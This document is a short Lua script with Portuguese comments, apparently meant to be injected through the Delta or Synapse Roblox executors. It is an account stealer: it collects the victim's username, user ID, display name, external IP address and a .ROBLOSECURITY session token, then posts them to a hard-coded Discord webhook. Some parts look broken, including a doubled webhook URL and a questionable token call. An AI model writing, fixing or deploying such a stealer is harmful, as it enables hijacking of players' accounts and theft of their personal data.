-- Delta Logger | github/seuuser/logger.lua  
-- Injeta em Delta, captura dados e manda para Discord via webhook  

local WEBHOOK = "https://discord.com/api/webhooks/https://discord.com/api/webhooks/1472317160696316269/kIAPEjBGwN_4F-DFxKh24Tq-P2xUjsW0SuMr2OqtzgCK9Q5QwsBm0sBxGsT-lu7jb_3B"   -- <─ altere aqui  

local Http  = game:GetService("HttpService")
local Plr   = game:GetService("Players").LocalPlayer
local req   = (syn and syn.request) or (http and http.request) or request

-- Coleta básica  
local t = {
    username = "DeltaLogger",
    content  = nil,
    embeds   = {
        {
            title = "👤 Conta capturada (Delta)",
            color = 0x000000,
            fields = {
                {name = "Username",   value = Plr.Name,          inline = true},
                {name = "UserID",     value = Plr.UserId,        inline = true},
                {name = "DisplayName",value = Plr.DisplayName,   inline = true},
                {name = "Hora (UTC)", value = os.date("!%Y-%m-%d %H:%M:%S"), inline = true}
            }
        }
    }
}

-- Pega IP externo  
req({Url = "https://api.ipify.org?format=json", Method = "GET", Callback = function(res)
    local ip = Http:JSONDecode(res.Body).ip
    table.insert(t.embeds[1].fields, {name = "IP", value = ip, inline = true})

    -- Pega .ROBLOSECURITY (Delta / Synapse)  
    local token = req({Url = "https://www.roblox.com/mobileapi/userinfo", Method = "GET", Headers = {Cookie = ".ROBLOSECURITY=" .. (Plr:GetSecurityToken() or "")}}).Body
    table.insert(t.embeds[1].fields, {name = "Token", value = "```" .. token .. "```", inline = false})

    -- Dispara tudo para o Discord  
    req({
        Url     = WEBHOOK,
        Method  = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body    = Http:JSONEncode(t)
    })
end})
